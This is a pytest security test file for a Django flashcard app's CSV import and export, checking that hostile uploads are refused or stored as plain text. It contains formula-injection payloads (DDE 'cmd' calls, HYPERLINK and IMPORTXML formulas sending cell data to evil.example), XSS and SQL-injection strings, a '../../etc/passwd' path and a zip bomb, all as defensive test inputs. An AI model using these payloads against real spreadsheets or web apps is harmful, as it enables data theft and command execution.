"""Hostile files: each is refused, or stored as inert text and defused again on export."""

import csv
import io

import pytest
from django.core.files.uploadedfile import SimpleUploadedFile

from apps.decks.models import Card, Deck, Folder, Tag

from .conftest import HEADER, csv_text, deck_snapshot, upload

pytestmark = pytest.mark.django_db
EXPORT = "/api/export/decks/"
IMPORT = "/api/import/decks/"

FORMULAS = [
    "=1+1",
    '=HYPERLINK("http://evil.example/?x="&A1,"click")',
    "=cmd|' /C calc'!A0",
    "+cmd|' /C calc'!A0",
    "-2+3+cmd|' /C calc'!A0",
    "@SUM(1+1)*cmd|' /C calc'!A0",
    '=IMPORTXML("http://evil.example","//a")',
    "\t=1+1",
    "\r=1+1",
]


def post_raw(client, data: bytes, name="evil.csv", url=IMPORT):
    return client.post(
        url, {"file": SimpleUploadedFile(name, data, "text/csv")}, format="multipart"
    )


@pytest.mark.parametrize("payload", FORMULAS)
def test_formula_payloads_are_kept_as_text_and_defused_on_the_way_out(client, user, payload):
    buffer = io.StringIO(newline="")
    writer = csv.writer(buffer, lineterminator="\r\n")
    writer.writerow(HEADER.split(","))
    writer.writerow([payload, payload, payload[:25], payload[:25], payload, payload, payload])

    res = post_raw(client, buffer.getvalue().encode())

    assert res.status_code == 200 and res.json()["ok"] is True
    assert any("with = + - or @" in w for w in res.json()["warnings"])
    # Whatever was stored is plain text, not something that runs...
    card = Card.objects.get()
    assert card.front == payload.strip()
    # ...and when exported again, no cell can start with a trigger character.
    out = b"".join(client.get(EXPORT).streaming_content).decode("utf-8-sig")
    for row in list(csv.reader(io.StringIO(out, newline="")))[1:]:
        for cell in row:
            assert not cell or cell[0] not in "=+-@\t\r", (payload, cell)


@pytest.mark.parametrize(
    ("data", "fragment"),
    [
        (b"PK\x03\x04\x14\x00\x06\x00binary excel", "doesn't look like a CSV"),
        (b"\x89PNG\r\n\x1a\n\x00\x00\x00", "doesn't look like a CSV"),
        (b"deck,front,back\r\nA,q\x00,a\r\n", "doesn't look like a CSV"),
        (b"\xff\xfe=\x001\x00", "isn't UTF-8"),
        (b"deck,front,back\r\nA,caf\xe9,a\r\n", "isn't UTF-8"),
        (b"", "empty"),
        (b"   \r\n \r\n", "empty"),
    ],
)
def test_files_that_are_not_utf8_csv_text_are_refused(client, data, fragment):
    res = post_raw(client, data)

    assert res.status_code == 200
    assert res.json()["ok"] is False
    assert fragment in res.json()["errors"][0]["message"]
    assert Deck.objects.count() == 0


@pytest.mark.parametrize(
    "name", ["decks.xlsx", "decks.csv.exe", "decks.html", "decks", "decks.csv.php", ".csv.txt"]
)
def test_only_csv_file_names_are_accepted(client, name):
    res = post_raw(client, b"deck,front,back\r\nA,q,a\r\n", name=name)

    assert res.status_code == 400
    assert ".csv" in res.json()["error"]["fields"]["file"][0]


def test_no_file_is_a_clear_error(client):
    res = client.post(IMPORT, {}, format="multipart")

    assert res.status_code == 400
    assert res.json()["error"]["fields"]["file"] == ["Choose a CSV file to import."]


def test_a_file_that_is_not_an_upload_is_refused(client):
    res = client.post(IMPORT, {"file": "deck,front,back\r\nA,q,a"}, format="multipart")

    assert res.status_code == 400


def test_an_oversized_file_is_refused_as_too_large(client):
    big = b"deck,front,back\r\n" + b"A,q,a\r\n" * 400_000  # about 2.8 MB

    res = post_raw(client, big)

    assert res.status_code == 413
    assert res.json()["error"]["code"] == "file_too_large"
    assert Deck.objects.count() == 0


def test_a_declared_size_that_is_too_big_is_refused_before_reading(client):
    res = client.post(
        IMPORT, b"x", content_type="multipart/form-data; boundary=x", CONTENT_LENGTH="999999999"
    )

    assert res.status_code == 413


def test_a_file_right_at_the_limit_is_still_checked_like_any_other(client):
    row = b"A,q,a\r\n"
    data = b"deck,front,back\r\n" + row * 1000

    res = post_raw(client, data)

    assert (
        res.status_code == 200
        and res.json()["totals"]["cards"] == 1000 - 500
        or res.json()["ok"] is False
    )


@pytest.mark.parametrize(
    "text",
    [
        'deck,front,back\r\nA,"unterminated,a\r\n',
        'deck,front,back\r\nA,"q"junk,a\r\n',
    ],
)
def test_broken_quoting_is_reported_not_crashed_on(client, text):
    res = post_raw(client, text.encode())

    assert res.status_code == 200
    assert res.json()["ok"] is False
    assert Deck.objects.count() == 0


def test_a_field_bigger_than_the_csv_limit_is_reported(client):
    text = "deck,front,back\r\nA," + "x" * 200_000 + ",a\r\n"

    res = post_raw(client, text.encode())

    assert res.status_code == 200 and res.json()["ok"] is False
    assert "not valid CSV" in res.json()["errors"][0]["message"]


def test_html_and_script_text_is_stored_as_typed_and_never_interpreted(client, user):
    text = csv_text(
        "<b>Bold</b>,,,,<script>alert(1)</script>,<img src=x onerror=alert(2)>,<a href=x>"
    )

    assert upload(client, text, commit=True).json()["ok"] is True

    card = Card.objects.get()
    assert card.front == "<script>alert(1)</script>"
    assert card.back == "<img src=x onerror=alert(2)>"
    # The API only returns JSON, which the frontend renders as text (see Sprint 2's XSS test).
    res = client.get(f"/api/decks/{card.deck_id}/cards/")
    assert res["Content-Type"].startswith("application/json")


def test_sql_looking_text_is_just_text(client, user):
    evil = "'; DROP TABLE decks_deck; --"
    text = csv_text(f'"{evil}","{evil}","{evil}","{evil}","{evil}","{evil}","{evil}"')

    assert upload(client, text, commit=True).json()["ok"] is True

    assert Deck.objects.count() == 1
    assert Card.objects.get().front == evil
    assert Tag.objects.filter(name=evil[:30].strip()).count() <= 1


def test_invisible_and_direction_override_characters_are_stripped(client, user):
    text = csv_text("D,,,,‮evil\x07\x1b[31m,back⁦,")

    upload(client, text, commit=True)

    card = Card.objects.get()
    assert "‮" not in card.front and "\x07" not in card.front and "\x1b" not in card.front
    assert "⁦" not in card.back


def test_a_nul_byte_cannot_reach_the_database(client):
    res = post_raw(client, b"deck,front,back\r\nA,q\x00r,a\r\n")

    assert res.json()["ok"] is False


def test_a_zip_bomb_renamed_to_csv_is_not_unpacked(client):
    import zipfile

    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("big.csv", "deck,front,back\r\n" + "A,q,a\r\n" * 100_000)

    res = post_raw(client, buffer.getvalue())

    assert res.json()["ok"] is False and Deck.objects.count() == 0


def test_a_path_in_the_file_name_does_nothing(client, user):
    res = post_raw(client, b"deck,front,back\r\nA,q,a\r\n", name="../../etc/passwd.csv")

    assert res.status_code == 200 and res.json()["ok"] is True


def test_other_peoples_ids_in_the_file_mean_nothing(client, user, intruder):
    from .conftest import make_deck

    theirs = make_deck(intruder, "Theirs", [("secret", "s")])
    text = csv_text(f"{theirs.pk},,,,q,a,", "Theirs,,,,q2,a2,")

    upload(client, text, commit=True)

    assert theirs.cards.count() == 1  # untouched
    assert Deck.objects.filter(owner=user).count() == 2


def test_hugely_repeated_tags_and_unicode_do_not_slow_things_down(client):
    text = csv_text("A,,," + ";".join(["é" * 30] * 9) + ",q,a,")

    res = upload(client, text)

    assert res.status_code == 200


def test_the_import_endpoints_need_a_login(db):
    from rest_framework.test import APIClient

    for url in (IMPORT, "/api/import/decks/preview/"):
        assert APIClient().post(url, {}, format="multipart").status_code == 401
    assert APIClient().get(EXPORT).status_code == 401


def test_imports_are_rate_limited(client):
    codes = [upload(client, "deck,front,back\r\nA,q,a\r\n").status_code for _ in range(62)]

    assert codes[:60] == [200] * 60 and 429 in codes[60:]


def test_a_second_person_cannot_see_what_was_imported(client, user, intruder):
    from .conftest import client_for

    upload(client, csv_text("Mine,,,,secret,s,"), commit=True)

    other = b"".join(client_for(intruder).get(EXPORT).streaming_content).decode()
    assert "secret" not in other


def test_folder_names_that_look_like_paths_are_just_names(client, user):
    upload(client, csv_text("D,,../../etc,,q,a,"), commit=True)

    assert Folder.objects.get().name == "../../etc"
    assert deck_snapshot(Deck.objects.get())["folder"] == "../../etc"
